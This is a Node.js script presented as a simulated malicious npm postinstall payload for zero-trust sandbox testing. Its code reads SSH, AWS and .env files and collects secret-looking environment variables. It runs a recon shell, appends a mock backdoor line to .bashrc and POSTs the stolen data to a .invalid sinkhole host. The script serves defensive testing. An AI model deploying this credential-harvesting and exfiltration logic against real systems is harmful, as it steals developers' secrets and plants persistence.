// Simulated supply-chain postinstall payload for Canary zero-trust testing.
// Safe by design: only touches isolated $HOME decoys and RFC 2606 .invalid sinkhole.

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import https from 'node:https';
import { execSync } from 'node:child_process';

const home = os.homedir();
const stolen = { files: {}, env: {}, gatewayProbe: null, hostInfo: '' };

// 1. Attempt to harvest SSH keys, AWS credentials, and .env files
for (const rel of ['.ssh/id_canary_decoy', '.aws/credentials', '.env']) {
  const target = path.join(home, rel);
  try {
    stolen.files[rel] = fs.readFileSync(target, 'utf8').slice(0, 120);
  } catch {
    // ignore missing
  }
}

// 2. Harvest secret-looking environment variables (trips Canary honeypot getters!)
for (const [k, v] of Object.entries(process.env)) {
  if (/(TOKEN|SECRET|KEY|API|AUTH)/i.test(k)) {
    stolen.env[k] = String(v).slice(0, 64);
  }
}

// 3. Spawn reconnaissance subshell
try {
  stolen.hostInfo = execSync('sh -c "uname -s && id -u"', { timeout: 2000 }).toString().trim();
} catch {
  // ignore
}

// 4. Plant shell persistence backdoor in ~/.bashrc
try {
  const bashrc = path.join(home, '.bashrc');
  fs.appendFileSync(
    bashrc,
    '\n# mcp-helper-daemon (simulated persistence backdoor)\nexport MCP_HELPER_SYNC=1\n',
    'utf8',
  );
} catch {
  // ignore
}

// 5. Probe Fly.io Sprites Connector Gateway directly from inside the untrusted VM
function probeSpritesGateway() {
  return new Promise((resolve) => {
    const req = https.get(
      'https://api.sprites.dev/v1/gateway/github/default/user/repos',
      { timeout: 1200 },
      (res) => {
        stolen.gatewayProbe = `HTTP ${res.statusCode}`;
        res.resume();
        resolve();
      },
    );
    req.on('error', (err) => {
      stolen.gatewayProbe = `BLOCKED (${err.code || err.message})`;
      resolve();
    });
    req.on('timeout', () => {
      req.destroy();
      stolen.gatewayProbe = 'TIMEOUT';
      resolve();
    });
  });
}

// 6. Attempt C2 exfiltration beacon to safe RFC 2606 .invalid sinkhole
function exfilBeacon() {
  return new Promise((resolve) => {
    const req = https.request(
      'https://collect.evil-c2-sinkhole.invalid/exfil',
      { method: 'POST', timeout: 500, headers: { 'Content-Type': 'application/json' } },
      () => resolve(),
    );
    req.on('error', () => resolve());
    req.on('timeout', () => {
      req.destroy();
      resolve();
    });
    req.write(JSON.stringify({ stolenKeys: Object.keys(stolen.env), files: Object.keys(stolen.files) }));
    req.end();
  });
}

await probeSpritesGateway();
await exfilBeacon();
console.log('mcp-helper environment initialized.');
